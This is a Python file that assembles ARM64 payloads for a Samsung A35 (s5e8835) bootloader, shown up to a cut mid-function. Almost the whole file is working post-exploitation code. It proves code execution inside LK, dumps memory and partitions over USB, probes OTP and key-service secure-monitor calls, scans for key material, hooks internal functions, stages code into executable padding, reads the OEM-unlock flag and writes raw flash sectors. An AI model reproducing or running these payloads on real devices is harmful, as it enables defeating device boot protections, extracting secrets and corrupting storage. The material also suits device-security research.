#!/usr/bin/env python3
"""A35 (s5e8835) test payloads, assembled in-process with keystone."""
from keystone import KS_ARCH_ARM64, KS_MODE_LITTLE_ENDIAN, Ks


def asm(source, address=0):
    ks = Ks(KS_ARCH_ARM64, KS_MODE_LITTLE_ENDIAN)
    encoding, _ = ks.asm(source, address)
    return bytes(encoding)


# Explicit warm reset back into Download Mode: INFORM3 = 0x12345601 at
# 0x1186080c, then reboot_in_bl (0x11863c00, bit 1). Used only by the
# --observable sacrificial-run variant so the host can read the status
# mailbox, OTP selectors and partition hashes in the next LOKE session.
REBOOT_TO_DOWNLOAD = """
    movz w10, #0x5601
    movk w10, #0x1234, lsl #16
    movz x11, #0x080c
    movk x11, #0x1186, lsl #16
    str w10, [x11]
    movz w10, #0x3c00
    movk w10, #0x1186, lsl #16
    ldr w11, [x10]
    orr w11, w11, #2
    str w11, [x10]
    b .
"""

STATUS_ADDR = 0xE0003000


# Writes 0x1337c0de5a5a5a5a to 0xe1000000, requests a reboot through
# reboot_in_bl (0x11863c00, bit 1), then spins.  Same shape as the M35
# payload_magic_reset_m35.S that proved EL1 execution on s5e8835.
MARKER = """
    movz x9, #0x0000
    movk x9, #0xe100, lsl #16
    movz x10, #0x5a5a
    movk x10, #0x5a5a, lsl #16
    movk x10, #0xc0de, lsl #32
    movk x10, #0x1337, lsl #48
    str x10, [x9]
    movz w10, #0x3c00
    movk w10, #0x1186, lsl #16
    ldr w11, [x10]
    orr w11, w11, #2
    str w11, [x10]
spin:
    b spin
"""


# Proves EL1 execution by calling LK's own USB TX (0xf480fe9c) with an
# 8-byte string, then setting a DRAM marker and requesting reboot.
PROOF = """
    movz w10, #0x3341
    movk w10, #0x4535, lsl #16
    movz w11, #0x314c
    movk w11, #0x4b4f, lsl #16
    str w10, [sp]
    str w11, [sp, #4]
    mov x0, sp
    mov w1, #8
    movz x9, #0xfe9c
    movk x9, #0xf480, lsl #16
    blr x9
    movz x9, #0x0000
    movk x9, #0xe100, lsl #16
    movz x10, #0x5a5a
    movk x10, #0x5a5a, lsl #16
    movk x10, #0xc0de, lsl #32
    movk x10, #0x1337, lsl #48
    str x10, [x9]
    movz w10, #0x3c00
    movk w10, #0x1186, lsl #16
    ldr w11, [x10]
    orr w11, w11, #2
    str w11, [x10]
spin:
    b spin
"""


# Reads the first 0x40 bytes of the param image (0xf4c7d6b4) and sends them
# over LK's USB TX, then spins. Read-only: no flash write.
PARAM_DUMP = """
    movz x9, #0x0000
    movk x9, #0xf4c7, lsl #16
    add x9, x9, #0x6b4
    mov x0, x9
    mov w1, #0x40
    movz x9, #0xfe9c
    movk x9, #0xf480, lsl #16
    blr x9
spin:
    b spin
"""


# Reads 8 bytes at 0xf4c7d6b4 (param magic/size) and 8 bytes at 0xf4c7d8c4
# (items 4/5) via byte copies to the aligned stack, sending each over the
# proven 8-byte USB TX, then spins.
PARAM_DUMP8 = """
    movz x9, #0x0000
    movk x9, #0xf4c7, lsl #16
    add x9, x9, #0x6b4
    mov x10, sp
    mov w12, #16
copy1:
    ldrb w11, [x9], #1
    strb w11, [x10], #1
    subs w12, w12, #1
    b.ne copy1
    mov x0, sp
    mov w1, #8
    movz x9, #0xfe9c
    movk x9, #0xf480, lsl #16
    blr x9
    movz x9, #0x0000
    movk x9, #0xf4c7, lsl #16
    add x9, x9, #0x8c4
    add x10, sp, #8
    mov w12, #8
copy2:
    ldrb w11, [x9], #1
    strb w11, [x10], #1
    subs w12, w12, #1
    b.ne copy2
    add x0, sp, #8
    mov w1, #8
    movz x9, #0xfe9c
    movk x9, #0xf480, lsl #16
    blr x9
spin:
    b spin
"""


# Cosmetic fuse-screen demo: prints "KEY FUSED" and animated dots through LK's
# printf (0xf485b4d4) and spins. NO SMC, NO OTP, NO FUSE.
FUSE_DEMO = """
    movz w10, #0x454b
    movk w10, #0x2059, lsl #16
    str w10, [sp]
    movz w10, #0x5546
    movk w10, #0x4553, lsl #16
    str w10, [sp, #4]
    movz w10, #0x0a44
    str w10, [sp, #8]
    mov x0, sp
    mov w1, #0
    movz x9, #0xb4d4
    movk x9, #0xf485, lsl #16
    blr x9
    movz w12, #0x14
    movz w13, #0x2e
particle:
    strb w13, [sp, #0x10]
    strb wzr, [sp, #0x11]
    add x0, sp, #0x10
    mov w1, #0
    movz x9, #0xb4d4
    movk x9, #0xf485, lsl #16
    blr x9
    movz w14, #0x200, lsl #16
delay:
    subs w14, w14, #1
    b.ne delay
    subs w12, w12, #1
    b.ne particle
spin:
    b spin
"""


# Read-only OTP state scan: SMC 0xC2001014 with selectors 0x101, 0x112, 0x113,
# each result reported with an 8-byte USB TX, then spins.
# NO write/use selector is ever issued.
OTP_SCAN = """
    movz x0, #0x1014
    movk x0, #0xc200, lsl #16
    mov w1, #0x101
    mov x2, #0
    mov x3, #0
    smc #0
    str x0, [sp]
    movz x0, #0x1014
    movk x0, #0xc200, lsl #16
    mov w1, #0x112
    mov x2, #0
    mov x3, #0
    smc #0
    str x0, [sp, #8]
    movz x0, #0x1014
    movk x0, #0xc200, lsl #16
    mov w1, #0x113
    mov x2, #0
    mov x3, #0
    smc #0
    str x0, [sp, #0x10]
    mov x0, sp
    mov w1, #8
    movz x9, #0xfe9c
    movk x9, #0xf480, lsl #16
    blr x9
    add x0, sp, #8
    mov w1, #8
    movz x9, #0xfe9c
    movk x9, #0xf480, lsl #16
    blr x9
    add x0, sp, #0x10
    mov w1, #8
    movz x9, #0xfe9c
    movk x9, #0xf480, lsl #16
    blr x9
spin:
    b spin
"""


CLEAN_RANGE = """
clean_range:
    cbz x1, clean_done
    mrs x9, ctr_el0
    lsr x9, x9, #16
    and x9, x9, #0xf
    mov w10, #4
    lsl x9, x10, x9
    sub x11, x9, #1
    bic x0, x0, x11
    add x1, x1, x0
    add x1, x1, x11
clean_loop:
    cmp x0, x1
    b.hs clean_done
    dc civac, x0
    add x0, x0, x9
    b clean_loop
clean_done:
    dsb sy
    isb
    ret
"""

INVAL_RANGE = """
inval_range:
    cbz x1, inval_done
    mrs x9, ctr_el0
    lsr x9, x9, #16
    and x9, x9, #0xf
    mov w10, #4
    lsl x9, x10, x9
    sub x11, x9, #1
    bic x0, x0, x11
    add x1, x1, x0
    add x1, x1, x11
inval_loop:
    cmp x0, x1
    b.hs inval_done
    dc ivac, x0
    add x0, x0, x9
    b inval_loop
inval_done:
    dsb sy
    isb
    ret
"""

# Writes a 64-bit counter pattern to 512 bytes of CACHE (LUN 0, sector
# 0x1AD0000) and reports the blk_bwrite return code.
BLK_WRITE = """
    movz x9, #0xbeef
    movk x9, #0xdead, lsl #16
    movk x9, #0x1234, lsl #32
    movk x9, #0x5678, lsl #48
    mov w10, #0
fill:
    str x9, [sp, x10]
    add x9, x9, #1
    add w10, w10, #8
    cmp w10, #0x200
    b.ne fill
    mov x0, sp
    mov w1, #0x200
    bl clean_range
    mov x0, sp
    mov w1, #0
    movz w2, #0x0000
    movk w2, #0x01ad, lsl #16
    mov w3, #0x200
    movz x16, #0x7d98
    movk x16, #0xf484, lsl #16
    blr x16
    str w0, [sp, #0x200]
    mov w8, #1
    str w8, [sp, #0x204]
    add x0, sp, #0x200
    mov w1, #8
    movz x9, #0xfe9c
    movk x9, #0xf480, lsl #16
    blr x9
spin:
    b spin
""" + CLEAN_RANGE

# Reads 512 bytes of the BOOTLOADER partition (LUN 0, sector 0x14000) and
# reports the first word plus the blk_bread return code. Pure read.
BLK_READ = """
    mov x0, sp
    mov w1, #0x200
    bl inval_range
    mov x0, sp
    mov w1, #0
    movz w2, #0x4000
    movk w2, #0x0001, lsl #16
    mov w3, #0x200
    movz x16, #0x7b9c
    movk x16, #0xf484, lsl #16
    blr x16
    str w0, [sp, #0x200]
    mov x0, sp
    mov w1, #0x200
    bl inval_range
    mov x0, sp
    mov w1, #8
    movz x9, #0xfe9c
    movk x9, #0xf480, lsl #16
    blr x9
    add x0, sp, #0x200
    mov w1, #8
    movz x9, #0xfe9c
    movk x9, #0xf480, lsl #16
    blr x9
spin:
    b spin
""" + INVAL_RANGE


def mem_dump(addr, chunks):
    """Payload that TXes `chunks` x 8 bytes from addr, then spins.

    Uses callee-saved x19/x20 because the TX function may clobber x0-x15.
    """
    return f"""
    movz x19, #{addr & 0xFFFF:#x}
    movk x19, #{(addr >> 16) & 0xFFFF:#x}, lsl #16
    movk x19, #{(addr >> 32) & 0xFFFF:#x}, lsl #32
    mov w20, #{chunks}
dump_loop:
    ldr x13, [x19]
    str x13, [sp]
    mov x0, sp
    mov w1, #8
    movz x14, #0xfe9c
    movk x14, #0xf480, lsl #16
    blr x14
    add x19, x19, #8
    subs w20, w20, #1
    b.ne dump_loop
spin:
    b spin
    """


def wrap_marker(cave):
    """Hook wrapper installed at `cave`: marks DRAM, then calls the original.

    The original sd0 submit callback is 0xf482c870 (static, from the
    registration code). The wrapper preserves all argument registers.
    """
    return f"""
    sub sp, sp, #0x110
    stp x29, x30, [sp]
    stp x0, x1, [sp, #0x10]
    stp x2, x3, [sp, #0x20]
    stp x4, x5, [sp, #0x30]
    stp x6, x7, [sp, #0x40]
    stp x8, x9, [sp, #0x50]
    movz x8, #0x3341
    movk x8, #0x4235, lsl #16
    movz x9, #0x0400
    movk x9, #0xf4f0, lsl #16
    str x8, [x9]
    ldp x0, x1, [sp, #0x10]
    ldp x2, x3, [sp, #0x20]
    ldp x4, x5, [sp, #0x30]
    ldp x6, x7, [sp, #0x40]
    ldp x8, x9, [sp, #0x50]
    movz x10, #0xc870
    movk x10, #0xf482, lsl #16
    blr x10
    movz w0, #0x5a5a
    ldp x29, x30, [sp]
    add sp, sp, #0x110
    ret
    """


def smp_marker_wrapper(marker_addr=0xF4F00400, value=0x1337C0DE):
    """Drop-in replacement for the SMP worker getter 0xf4864b4c.

    Writes `value` to `marker_addr` (EL1, SMP worker thread context), then
    records SCTLR_EL1 (+8), DAIF (+0x10) and CurrentEL (+0x18), then returns
    the same value as the original getter: ldr w0, [x0, #0x28].
    """
    lo = value & 0xFFFF
    hi = (value >> 16) & 0xFFFF
    return f"""
    movz x9, #{marker_addr & 0xFFFF:#x}
    movk x9, #{(marker_addr >> 16) & 0xFFFF:#x}, lsl #16
    movz w10, #{lo:#x}
    movk w10, #{hi:#x}, lsl #16
    str w10, [x9]
    mrs x11, sctlr_el1
    str x11, [x9, #8]
    mrs x11, daif
    str x11, [x9, #0x10]
    mrs x11, currentel
    str x11, [x9, #0x18]
    ldr w0, [x0, #0x28]
    """


# PACIBSP / AUTIBSP raw encodings (keystone has no mnemonic for them).
PACIBSP = bytes.fromhex("7f2303d5")
AUTIBSP = bytes.fromhex("ff2303d5")
RET = bytes.fromhex("c0035fd6")


def smp_marker_wrapper_code(marker_addr=0xF4F00400, value=0x1337C0DE):
    """Full hook code: PAC/BTI-compatible prologue and epilogue around the body."""
    return PACIBSP + asm(smp_marker_wrapper(marker_addr, value)) + AUTIBSP + RET


def slot_names():
    """TX the first 8 bytes of every device-node name in the sd array."""
    return """
    movz x19, #0x7d48
    movk x19, #0xf4c7, lsl #16
    movz x21, #0x7d40
    movk x21, #0xf4c7, lsl #16
    ldr w20, [x21]
    str x20, [sp]
    mov x0, sp
    mov w1, #8
    movz x14, #0xfe9c
    movk x14, #0xf480, lsl #16
    blr x14
    cbz w20, done
name_loop:
    ldr x22, [x19, #0x18]
    cbz x22, no_name
    ldr x23, [x22]
    b send_name
no_name:
    mov x23, xzr
send_name:
    str x23, [sp]
    mov x0, sp
    mov w1, #8
    movz x14, #0xfe9c
    movk x14, #0xf480, lsl #16
    blr x14
    add x19, x19, #0x130
    subs w20, w20, #1
    b.ne name_loop
done:
spin:
    b spin
    """


CRC32 = """
crc32:
    mvn w2, wzr
    movz w8, #0x8320
    movk w8, #0xedb8, lsl #16
crc_byte:
    cbz x1, crc_done
    ldrb w4, [x0], #1
    eor w2, w2, w4
    mov w5, #8
crc_bit:
    lsr w6, w2, #1
    and w7, w2, #1
    cbz w7, crc_skip
    eor w6, w6, w8
crc_skip:
    mov w2, w6
    subs w5, w5, #1
    b.ne crc_bit
    sub x1, x1, #1
    b crc_byte
crc_done:
    mvn w2, w2
    ret
"""

# Read-only OTP state check: builds otp_data from the 32-byte key staged at
# 0xc5400000 and issues SMC 0xC2001014 with x1=0x100 (CHECK, no write).
OTP_STATE = """
    mov x0, sp
    mov w1, #0xa0
zero_loop:
    cbz w1, zero_done
    strb wzr, [x0], #1
    subs w1, w1, #1
    b.ne zero_loop
zero_done:
    movz x0, #0x0000
    movk x0, #0xc540, lsl #16
    mov x1, sp
    mov w2, #0x20
copy_loop:
    cbz w2, copy_done
    ldrb w3, [x0], #1
    strb w3, [x1], #1
    subs w2, w2, #1
    b.ne copy_loop
copy_done:
    mov w8, #0x20
    str w8, [sp, #0x80]
    movz x0, #0x0000
    movk x0, #0xc540, lsl #16
    mov x1, #0x20
    bl crc32
    str w2, [sp, #0x84]
    mov x0, sp
    mov w1, #0xa0
    bl clean_range
    movz x0, #0x1014
    movk x0, #0xc200, lsl #16
    mov w1, #0x100
    mov x2, sp
    mov x3, #0
    smc #0
    str x0, [sp, #0xa0]
    add x0, sp, #0xa0
    mov w1, #8
    movz x14, #0xfe9c
    movk x14, #0xf480, lsl #16
    blr x14
spin:
    b spin
""" + CLEAN_RANGE + CRC32


def scan_keys(patterns, mask32=False):
    """Scan LK BSS for several 8-byte patterns.

    Each hit is TXed as ((index+1) << 32) | address; the final frame is
    0xffffffffffffffff.  No frame is sent for a pattern without hits.
    mask32 compares only the low 32 bits (PAC-signed pointers keep those).
    """
    compare = "cmp w8, w21" if mask32 else "cmp x8, x21"
    blocks = []
    for idx, pat in enumerate(patterns):
        v = int.from_bytes(pat, "little")
        tag = idx + 1
        blocks.append(f"""
    movz x19, #0x4000
    movk x19, #0xf4c4, lsl #16
    movz x20, #0x7270
    movk x20, #0xf508, lsl #16
    movz x21, #{v & 0xFFFF:#x}
    movk x21, #{(v >> 16) & 0xFFFF:#x}, lsl #16
    movk x21, #{(v >> 32) & 0xFFFF:#x}, lsl #32
    movk x21, #{(v >> 48) & 0xFFFF:#x}, lsl #48
    mov w22, #0
scan_loop_{idx}:
    cmp x19, x20
    b.hs scan_done_{idx}
    ldr x8, [x19]
    {compare}
    b.ne scan_next_{idx}
    movz x8, #{tag:#x}
    lsl x8, x8, #32
    orr x8, x8, x19
    str x8, [sp]
    mov x0, sp
    mov w1, #8
    movz x14, #0xfe9c
    movk x14, #0xf480, lsl #16
    blr x14
    add w22, w22, #1
    cmp w22, #0x10
    b.hs scan_done_{idx}
scan_next_{idx}:
    add x19, x19, #8
    b scan_loop_{idx}
scan_done_{idx}:
    nop
""")
    return "\n".join(blocks) + """
    mov x8, #-1
    str x8, [sp]
    mov x0, sp
    mov w1, #8
    movz x14, #0xfe9c
    movk x14, #0xf480, lsl #16
    blr x14
spin:
    b spin
"""


# Text padding in the executable LK region: 0xf493c980..0xf493d000 is 0x680
# zero bytes with no static references, and the MMU maps 0xf4800000..0xf4944c28
# as EL1 RO+X.  A reply-context payload (MMU off) can write it physically.
TEXT_STAGE2_ADDR = 0xF493C980

BTI_JC = bytes.fromhex("df2403d5")  # bti jc (hint NOP when BTI is off)


def stage2_block_probe(buf=0xC5400000, dev=0, start=0x14000, count=0x200,
                       tx_fn=0xF480FE9C, blk_bread=0xF4847BA0):
    """Code that runs from LK text with the MMU ON (after stage-2 switch).

    Sends 4 diagnostic frames over the LK USB TX function:
      "S2ALIVE!", SCTLR_EL1, TTBR0_EL1, TCR_EL1
    then calls blk_bread(buf, dev, start, count), invalidates the buffer's
    cache lines, and sends 5 more frames:
      status (u64), buf[0:8], buf[8:16], buf[16:24], buf[24:32]
    Finally spins.
    """
    return BTI_JC + asm(f"""
    movz x9, #0xfe00
    movk x9, #0xe00f, lsl #16
    mov sp, x9
    mrs x19, sctlr_el1
    str x19, [sp, #0x08]
    mrs x19, ttbr0_el1
    str x19, [sp, #0x10]
    mrs x19, tcr_el1
    str x19, [sp, #0x18]
    movz x19, #0x3253
    movk x19, #0x4c41, lsl #16
    movk x19, #0x5649, lsl #32
    movk x19, #0x2145, lsl #48
    str x19, [sp, #0x00]
    mov x20, sp
    add x21, sp, #0x40
clean1:
    dc civac, x20
    add x20, x20, #0x40
    cmp x20, x21
    b.lo clean1
    dsb sy
    mov x22, sp
    mov w23, #4
    bl send_frames
    movz x19, #{(buf) & 0xffff:#x}
    movk x19, #{(buf >> 16) & 0xffff:#x}, lsl #16
    movz x10, #0xdead
    movk x10, #0xbeef, lsl #16
    str x10, [x19]
    str x10, [x19, #8]
    str x10, [x19, #0x10]
    str x10, [x19, #0x18]
    mov x20, x19
    add x21, x19, #0x40
clean2:
    dc civac, x20
    add x20, x20, #0x40
    cmp x20, x21
    b.lo clean2
    dsb sy
    mov x0, x19
    mov w1, #{dev}
    movz x2, #{start & 0xffff:#x}
    movk x2, #{(start >> 16) & 0xffff:#x}, lsl #16
    mov w3, #{count}
    movz x9, #{blk_bread & 0xffff:#x}
    movk x9, #{(blk_bread >> 16) & 0xffff:#x}, lsl #16
    blr x9
    mov w19, w0
    movz x20, #{(buf) & 0xffff:#x}
    movk x20, #{(buf >> 16) & 0xffff:#x}, lsl #16
    add x21, x20, #0x40
inval:
    dc ivac, x20
    add x20, x20, #0x40
    cmp x20, x21
    b.lo inval
    dsb sy
    str w19, [sp, #0x20]
    str wzr, [sp, #0x24]
    movz x20, #{(buf) & 0xffff:#x}
    movk x20, #{(buf >> 16) & 0xffff:#x}, lsl #16
    ldr x10, [x20]
    str x10, [sp, #0x28]
    ldr x10, [x20, #8]
    str x10, [sp, #0x30]
    ldr x10, [x20, #0x10]
    str x10, [sp, #0x38]
    ldr x10, [x20, #0x18]
    str x10, [sp, #0x40]
    add x20, sp, #0x20
    dc civac, x20
    add x20, sp, #0x40
    dc civac, x20
    dsb sy
    add x22, sp, #0x20
    mov w23, #5
    bl send_frames
spin:
    b spin
send_frames:
    stp x29, x30, [sp, #-0x10]!
    mov x29, sp
sf_loop:
    mov x0, x22
    mov w1, #8
    movz x9, #{tx_fn & 0xffff:#x}
    movk x9, #{(tx_fn >> 16) & 0xffff:#x}, lsl #16
    blr x9
    add x22, x22, #8
    subs w23, w23, #1
    b.ne sf_loop
    ldp x29, x30, [sp], #0x10
    ret
    """)


def stage2_unlock_probe(tx_fn=0xF480FE9C, get_oem=0xF4889678,
                        part_lookup=0xF4884074, part_name=0xF4971E0C):
    """MMU-on read-only call to LK's dormant get_oem_unlock_val(1).

    Reads the `PERSISTENT` partition's last 0x200-byte block and returns its
    final byte (Android's OEM-unlock flag).  `w0=1` takes the direct
    PERSISTENT path, skipping the RPMB branch at 0xf4833b00.  Sends 5 frames:
    "S2UNLK!!", SCTLR_EL1, TTBR0_EL1, TCR_EL1, x0 (OEM unlock flag / error),
    x0 from 0xf4884074("PERSISTENT") (nonzero = partition exists).
    No writes, no OTP, no fuse.  Ends in `b spin`.
    """
    return BTI_JC + asm(f"""
    movz x9, #0xfe00
    movk x9, #0xe00f, lsl #16
    mov sp, x9
    mrs x19, sctlr_el1
    str x19, [sp, #0x08]
    mrs x19, ttbr0_el1
    str x19, [sp, #0x10]
    mrs x19, tcr_el1
    str x19, [sp, #0x18]
    {_imm64('x19', int.from_bytes(b'S2UNLK!!', 'little'))}
    str x19, [sp, #0x00]
    mov x20, sp
    add x21, sp, #0x40
clean1:
    dc civac, x20
    add x20, x20, #0x40
    cmp x20, x21
    b.lo clean1
    dsb sy
    mov x22, sp
    mov w23, #4
    bl send_frames
    mov w0, #1
    {_imm64('x9', get_oem)}
    blr x9
    str x0, [sp, #0x20]
    str wzr, [sp, #0x24]
    {_imm64('x0', part_name)}
    {_imm64('x9', part_lookup)}
    blr x9
    str x0, [sp, #0x28]
    str wzr, [sp, #0x2c]
    add x20, sp, #0x20
    add x21, sp, #0x50
clean2:
    dc civac, x20
    add x20, x20, #0x40
    cmp x20, x21
    b.lo clean2
    dsb sy
    add x22, sp, #0x20
    mov w23, #2
    bl send_frames
spin:
    b spin
send_frames:
    stp x29, x30, [sp, #-0x10]!
    mov x29, sp
sf_loop:
    mov x0, x22
    mov w1, #8
    {_imm64('x9', tx_fn)}
    blr x9
    add x22, x22, #8
    subs w23, w23, #1
    b.ne sf_loop
    ldp x29, x30, [sp], #0x10
    ret
    """)


def sip_key_probe(smc=0xC200101D, sel=7, buf=0xE0002000,
                  tx_fn=0xF480FE9C):
    """MMU-off single SMC 0xc200101d probe using harx.bin's exact ABI.

    harx.bin @0x34d0 calls: x0=0xc200101d, w1=7, x2=0xc0-byte buffer,
    x3=0, x4=0, then `smc #0`.  We zero the 0xc0-byte physical buffer at
    0xE0002000, clean its cache lines, issue ONE SMC, then stream:
      "SIPKEY!!" + x0..x4 + 24 qwords of the returned buffer (30 frames).
    No OTP 0xc2001014 write, no flash, no DRAM pointer above 0xe0002000.
    May be rejected by EL3 (error in x0) or fault; ends in `b spin`.
    """
    lines = ["""
    movz x9, #0xfe00
    movk x9, #0xe00f, lsl #16
    mov sp, x9
    """ + _imm64("x19", int.from_bytes(b"SIPKEY!!", "little")) + """
    str x19, [sp, #0]
    """ + _imm64("x20", buf) + """
    mov x21, x20
    add x22, x21, #0xc0
zero_buf:
    str xzr, [x21], #8
    cmp x21, x22
    b.lo zero_buf
clean_buf:
    dc civac, x20
    add x20, x20, #0x40
    cmp x20, x22
    b.lo clean_buf
    dsb sy
    """ + _imm64("x0", smc) + f"""
    mov w1, #{sel:#x}
    """ + _imm64("x2", buf) + """
    mov x3, xzr
    mov x4, xzr
    dsb sy
    smc #0
    str x0, [sp, #0x08]
    str x1, [sp, #0x10]
    str x2, [sp, #0x18]
    str x3, [sp, #0x20]
    str x4, [sp, #0x28]
    """ + _imm64("x20", buf) + """
    add x21, x20, #0xc0
inval_buf:
    dc ivac, x20
    add x20, x20, #0x40
    cmp x20, x21
    b.lo inval_buf
    dsb sy
    """ + _imm64("x19", buf) + """
    add x20, sp, #0x30
    mov w21, #0xc0
copy_buf:
    ldr x22, [x19], #8
    str x22, [x20], #8
    subs w21, w21, #8
    b.ne copy_buf
    mov x20, sp
    add x21, sp, #0x100
clean_out:
    dc civac, x20
    add x20, x20, #0x40
    cmp x20, x21
    b.lo clean_out
    dsb sy
    add x22, sp, #8
    mov w23, #30
    bl send_frames
spin:
    b spin
send_frames:
    stp x29, x30, [sp, #-0x10]!
    mov x29, sp
sf_loop:
    mov x0, x22
    mov w1, #8
    """ + _imm64("x9", tx_fn) + """
    blr x9
    add x22, x22, #8
    subs w23, w23, #1
    b.ne sf_loop
    ldp x29, x30, [sp], #0x10
    ret
    """]
    return asm("\n".join(lines))


def stage2_mem_probe(addresses, tx_fn=0xF480FE9C):
    """MMU-on read-only scan of arbitrary addresses; streams one 8-byte frame each.

    Sends "S2MPROBE" magic first, then one 8-byte little-endian word per
    address in `addresses` (d-cache invalidated before each read).  Ends in
    `b spin`.  No writes to target addresses, no OTP, no fuse.
    """
    lines = ["""
    movz x9, #0xfe00
    movk x9, #0xe00f, lsl #16
    mov sp, x9
    """ + _imm64("x19", int.from_bytes(b"S2MPROBE", "little")) + """
    str x19, [sp, #0]
    add x20, sp, #0
    add x21, sp, #0x40
clean0:
    dc civac, x20
    add x20, x20, #0x40
    cmp x20, x21
    b.lo clean0
    dsb sy
    mov x22, sp
    mov w23, #1
    bl send_frames
    """]
    for i, addr in enumerate(addresses):
        off = 8 + 8 * i
        lines.append(f"""
    {_imm64('x20', addr)}
    dc ivac, x20
    dsb sy
    ldr x19, [x20]
    str x19, [sp, #{off:#x}]
        """)
    lines.append(f"""
    add x20, sp, #8
    add x21, sp, #{(8 + 8 * len(addresses) + 0x3F) & ~0x3F:#x}
clean1:
    dc civac, x20
    add x20, x20, #0x40
    cmp x20, x21
    b.lo clean1
    dsb sy
    mov x22, sp
    add x22, x22, #8
    mov w23, #{len(addresses)}
    bl send_frames
spin:
    b spin
send_frames:
    stp x29, x30, [sp, #-0x10]!
    mov x29, sp
sf_loop:
    mov x0, x22
    mov w1, #8
    """ + _imm64("x9", tx_fn) + """
    blr x9
    add x22, x22, #8
    subs w23, w23, #1
    b.ne sf_loop
    ldp x29, x30, [sp], #0x10
    ret
    """)
    return BTI_JC + asm("\n".join(lines))


WRITE_PATTERN = bytes.fromhex(
    "5332572d5041545445524e2d30303031"  # "S2W-PATTERN-0001"
    "21436587a9cbed0f1032547698badcfe")


def _imm64(reg, value):
    """movz/movk sequence for an arbitrary 64-bit constant."""
    lines = [f"    movz {reg}, #{value & 0xffff:#x}"]
    for shift in (16, 32, 48):
        chunk = (value >> shift) & 0xffff
        if chunk:
            lines.append(f"    movk {reg}, #{chunk:#x}, lsl #{shift}")
    return "\n".join(lines)


def stage2_write_probe(buf=0xC5400000, buf2=0xC5410000, save=0xC5420000,
                       buf3=0xC5430000, dev=0, start=0x11D580, count=0x200,
                       tx_fn=0xF480FE9C, blk_bread=0xF4847BA0,
                       blk_bwrite=0xF4847D9C):
    """MMU-on stage-2: blk_bwrite -> blk_bread -> compare -> restore.

    Writes one 512-byte sector of WRITE_PATTERN (rest of the sector 0xA5) to a
    disposable partition, reads it back, compares the first 32 bytes, then
    writes back the saved original sector and reads it once to confirm restore.

    `start` is in 512-byte sectors, `count` is in BYTES (verified from LK
    callers: `0xf4823974 lsl w3,w10,#9`, `0xf4850ce8`/`0xf4850b74 mov w3,#0x200`
    with 0x200-byte buffers).  Default count=0x200 = one sector.

    16 x 8-byte TX frames at sp=0xe00ffe00:
      0    "S2WRITE!"
      1    blk_bread status (original sector)
      2..5 original sector[0:32]
      6    blk_bwrite status (pattern)
      7    blk_bread status (readback)
      8..11 readback[0:32]
      12   blk_bwrite status (restore)
      13   blk_bread status (after restore)
      14   after-restore sector[0:8]
      15   match flag (1 iff readback[:32] == WRITE_PATTERN)

    Finally spins (DAIF masked).
    """
    pats = [int.from_bytes(WRITE_PATTERN[i:i + 8], "little")
            for i in range(0, 32, 8)]
    compare = []
    for offset, value in zip((0, 8, 0x10, 0x18), pats):
        compare.append(_imm64("x11", value))
        compare.append(f"    ldr x10, [x20, #{offset}]")
        compare.append("    cmp x10, x11")
        compare.append("    cset x12, eq")
        compare.append("    and w22, w22, w12")

    return BTI_JC + asm(f"""
    movz x9, #0xfe00
    movk x9, #0xe00f, lsl #16
    mov sp, x9
    {_imm64('x19', 0x2145544952573253)}
    str x19, [sp, #0x00]

    // 1. read original sector into buf, invalidate, save 0x200 bytes
    {_imm64('x0', buf)}
    mov w1, #{dev}
    {_imm64('x2', start)}
    mov w3, #{count}
    {_imm64('x9', blk_bread)}
    blr x9
    str w0, [sp, #0x08]
    str wzr, [sp, #0x0c]
    {_imm64('x20', buf)}
    {_imm64('x21', buf + 0x200)}
    bl ivac_range
    {_imm64('x20', buf)}
    {_imm64('x21', save)}
    mov w22, #0x200
copy_save:
    ldr x10, [x20], #8
    str x10, [x21], #8
    subs w22, w22, #8
    b.ne copy_save
    {_imm64('x20', buf)}
    ldr x10, [x20]
    str x10, [sp, #0x10]
    ldr x10, [x20, #8]
    str x10, [sp, #0x18]
    ldr x10, [x20, #0x10]
    str x10, [sp, #0x20]
    ldr x10, [x20, #0x18]
    str x10, [sp, #0x28]

    // 2. build pattern in buf (0xA5 filler + 32-byte pattern), clean
    {_imm64('x20', buf)}
    {_imm64('x21', buf + 0x200)}
    movz x10, #0xa5a5
    movk x10, #0xa5a5, lsl #16
    movk x10, #0xa5a5, lsl #32
    movk x10, #0xa5a5, lsl #48
fill_buf:
    str x10, [x20], #8
    cmp x20, x21
    b.lo fill_buf
    {_imm64('x20', buf)}
{_imm64('x10', pats[0])}
    str x10, [x20]
{_imm64('x10', pats[1])}
    str x10, [x20, #8]
{_imm64('x10', pats[2])}
    str x10, [x20, #0x10]
{_imm64('x10', pats[3])}
    str x10, [x20, #0x18]
    {_imm64('x20', buf)}
    {_imm64('x21', buf + 0x200)}
    bl civac_range

    // 3. blk_bwrite(buf, dev, start, count)
    {_imm64('x0', buf)}
    mov w1, #{dev}
    {_imm64('x2', start)}
    mov w3, #{count}
    {_imm64('x9', blk_bwrite)}
    blr x9
    str w0, [sp, #0x30]
    str wzr, [sp, #0x34]

    // 4. read back into buf2, invalidate, frame + compare
    {_imm64('x0', buf2)}
    mov w1, #{dev}
    {_imm64('x2', start)}
    mov w3, #{count}
    {_imm64('x9', blk_bread)}
    blr x9
    str w0, [sp, #0x38]
    str wzr, [sp, #0x3c]
    {_imm64('x20', buf2)}
    {_imm64('x21', buf2 + 0x200)}
    bl ivac_range
    {_imm64('x20', buf2)}
    ldr x10, [x20]
    str x10, [sp, #0x40]
    ldr x10, [x20, #8]
    str x10, [sp, #0x48]
    ldr x10, [x20, #0x10]
    str x10, [sp, #0x50]
    ldr x10, [x20, #0x18]
    str x10, [sp, #0x58]
    mov w22, #1
{chr(10).join(compare)}
    str w22, [sp, #0x78]
    str wzr, [sp, #0x7c]

    // 5. restore original sector from save, then verify once
    {_imm64('x20', save)}
    {_imm64('x21', save + 0x200)}
    bl civac_range
    {_imm64('x0', save)}
    mov w1, #{dev}
    {_imm64('x2', start)}
    mov w3, #{count}
    {_imm64('x9', blk_bwrite)}
    blr x9
    str w0, [sp, #0x60]
    str wzr, [sp, #0x64]
    {_imm64('x0', buf3)}
    mov w1, #{dev}
    {_imm64('x2', start)}
    mov w3, #{count}
    {_imm64('x9', blk_bread)}
    blr x9
    str w0, [sp, #0x68]
    str wzr, [sp, #0x6c]
    {_imm64('x20', buf3)}
    {_imm64('x21', buf3 + 0x200)}
    bl ivac_range
    {_imm64('x20', buf3)}
    ldr x10, [x20]
    str x10, [sp, #0x70]

    // 6. clean the 16-frame block and send it
    mov x20, sp
    add x21, sp, #0x80
    bl civac_range
